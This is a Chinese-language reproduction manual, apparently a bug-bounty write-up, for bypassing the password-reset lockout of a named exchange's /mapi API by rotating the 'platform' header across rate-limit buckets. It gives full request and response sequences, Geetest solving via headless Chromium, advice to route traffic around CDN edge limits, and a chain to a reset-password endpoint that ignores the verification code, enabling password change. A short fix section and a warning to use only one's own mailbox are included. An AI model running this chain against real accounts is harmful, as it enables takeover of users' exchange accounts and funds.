# 交易所 /mapi 找回密码验码接口：platform 头分桶 → 5 倍尝试额度 + 4 小时锁定旁路（yubit 复现手册）

## 一、结论

`POST /mapi/user/public/v1/user-certifications`（type=email，即「用邮箱验证码换 reset_token」那一步）的
「5 次错误 / 4 小时锁定」计数桶，键里包含**客户端完全可控的 `platform` 请求头**。

| 维度 | 取值 | 约束 |
|---|---|---|
| platform | `pcweb` / `h5` / `android` / `ios` / `pc` | 白名单之外（web、mini、任意串、空、缺失）一律 `20000117 client platform is required in login` |
| 邮箱 | 请求体 RSA 加密前的 `email` | 同一邮箱共享「同 platform 桶」的计数 |
| Cookie / 出口 IP | — | 实测不参与该接口的分桶（换出口不影响） |

后果两层：

1. **额度放大 5 倍**：5 个 platform 值 × 5 次/4h = 25 次/4h/邮箱。
2. **锁定旁路（真正的问题）**：锁定按桶生效而非按邮箱。pcweb 已 `20000089` 锁定后，
   `platform: ios` 桶仍是 `left_times=4`，**提交真实邮件码直接 `code:0` 并签发 `reset_token`**。
   即 4 小时锁定对「已经拿到验证码的攻击者」没有任何阻断作用。

## 二、前置条件

1. 443 可达即可，**零账号 / 零 Cookie / 零 Token**（公开找回密码接口）。
2. 目标前端 chunk 中取生产 RSA 公钥（`MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A...`），
   加密方式 **RSA-OAEP + SHA-256**；明文字节超约 190B 时按 ~114 字节分块分别加密后拼接。
   请求体统一为 `{"data": "<base64(密文)>"}`。
3. 发码接口 `/mapi/user/public/v1/email-code-send-en` 强制极验 v3（可用无头 Chromium 自动解 validate）。
4. 一个**自控邮箱**且能收信（第 5 步闭环要用真实码）。
5. 通道建议：EdgeOne 回源 IP + `Host: <目标域名>` + `Connection: close`，规避坏 pod；
   请求串行 ≥2.5s，单出口高频先撞边缘 403（不是应用层限速）。

## 三、复现步骤（每步都要留证）

### 1) 打满 pcweb 桶
```
POST /mapi/user/public/v1/user-certifications
Host: <TARGET>
platform: pcweb
Content-Type: application/json
Connection: close

{"data":"<RSA-OAEP({\"type\":\"email\",\"email\":\"<自有邮箱>\",\"verify_code\":\"000000\"})>"}
```
→ `HTTP 200 {"code":20007009,"data":{"is_bind_email":false,"reset_token":"","left_times":4},"message":"The verification code is incorrect..."}`

同请求再发 4 次：`left_times` 4→3→2→1 → 第 5 次
`{"code":20000089,"message":"user login locked, please try again at 4 hours after"}`

判据：`left_times` 逐次递减到 20000089，说明 pcweb 桶已锁。

### 2) 证明分桶：只改 platform 头
```
platform: h5
```
→ `{"code":20007009,"data":{"left_times":4},"message":"The verification code is incorrect..."}`

再各 1 次 `android` / `ios` / `pc` → 均 `left_times=4`。
`platform: web` / `mini` / 随机串 / 空 / 缺失 → `{"code":20000117,"message":"client platform is required in login"}`。

判据：新 platform 值把锁定态打回 `left_times=4`，且旧桶（pcweb）仍 `20000089` ⇒ 分桶成立。

### 3) 排除「重发码重置了锁」
重新调用 `/v1/email-code-send-en` 发一封新找回码，再看 pcweb → 仍 `20000089`。
⇒ 锁不是被新码重置，而是纯粹的桶隔离。

### 4) 旁路后的真实闭环（关键一步）
```
# a) 发真实找回码
POST /mapi/user/public/v1/email-code-send-en
{"data":"<RSA-OAEP({\"captcha_type\":\"geetest\",\"geetest_challenge\":\"...\",
  \"geetest_validate\":\"...\",\"geetest_seccode\":\"...\",
  \"email\":\"<自有邮箱>\",\"lang\":\"en-US\",\"email_type\":\"email_type_find_password\"})>"}
# -> {"code":0,"data":null,"message":"success"}  然后读邮件取 6 位码

# b) pcweb 仍为 20000089 锁定的状态下，用另一个桶提交真实码
POST /mapi/user/public/v1/user-certifications
platform: ios
{"data":"<RSA-OAEP({\"type\":\"email\",\"email\":\"<自有邮箱>\",\"verify_code\":\"<邮件6位码>\"})>"}
```
→ `HTTP 200 {"code":0,"data":{"is_bind_email":true,"vague_email":"***@<REDACTED>","reset_token":"<REDACTED>","left_times":0},"message":"success"}`

判据：**在另一 platform 桶仍锁着的情况下拿到 `reset_token`**，才叫锁定旁路成立。
仅有 `left_times=4` 的差异只说明分桶，不说明能绕过。

### 5) 串联改密（另见同站题：reset-password 不校验 verify_code）
```
POST /mapi/user/public/v2/reset-password
{"data":"<RSA-OAEP({\"type\":\"email\",\"email\":\"<自有邮箱>\",
  \"verify_code\":\"999999\",\"password\":\"<新口令>\",\"reset_token\":\"<步骤4 token>\"})>"}
# -> {"code":0,"data":null,"message":"success"}
```
再用 `/v2/password-auth` 复核新口令 `code:0`、旧口令 `20000103` 才算真实生效。
⚠ 这条会真改密码，只在自己的账号/自有邮箱上做。

## 四、附带观察

- `/mapi/user/public/v2/password-auth` 在 `platform: pcweb` 同样返回 `20000089`，
  说明「锁定按 platform 分桶」不止于找回码接口，口令尝试锁也可同法切换桶。
- `left_times=0` 出现在成功响应里，可作为「该桶配额已用尽」的标志。

## 五、影响定量（不要吹大）

- 6 位邮箱码空间 10^6；25 次/4h ≈ 0.0025%，**不构成验证码爆破**。
- 真正风险：① 锁定机制失效 —— 已泄露/已旁路获取验证码的一方不被 4 小时锁阻断；
  ② 组合链 —— 分桶拿 token + 终态接口不校验 verify_code ⇒ 改密；
  ③ 定向 DoS 变弱：5 桶×5 次烧完后仍可换 platform 继续（但真正卡点是发码侧极验）。
- 修复视角：计数键必须用**服务端可信维度**（邮箱 + 真实客户端来源），不能含 `platform` 这类客户端声明的展示/渠道字段；
  锁定应作用于「邮箱」或「凭据」本身，而不是「邮箱×渠道」。

## 六、常见失败原因

1. `platform` 用了 `web` / `mini` / 大小写变体 → `20000117`，被误判为「该头无效」。白名单是 `pcweb/h5/android/ios/pc`。
2. 没先打满一个桶就直接换 platform → 看到 `left_times=4` 无法区分「新桶」和「本来就没消耗」。
3. 用 RSA PKCS#1 v1.5 或 SHA-1 OAEP 加密 → 解密失败，看不到 `left_times`；必须 OAEP-SHA256。
4. 明文未分块 → 同上。
5. 只验证「新 platform 是 4」就收工 → 必须做到「旧桶锁定态下用新桶提交真实码拿到 reset_token」。
6. 走代理统一出口且中间层改写头 → `trust_env=False` 或 `--noproxy '*'`，并逐请求记录实际发送的头。
7. 锁真实用户：锁定是真实的，验证请一律用自控邮箱。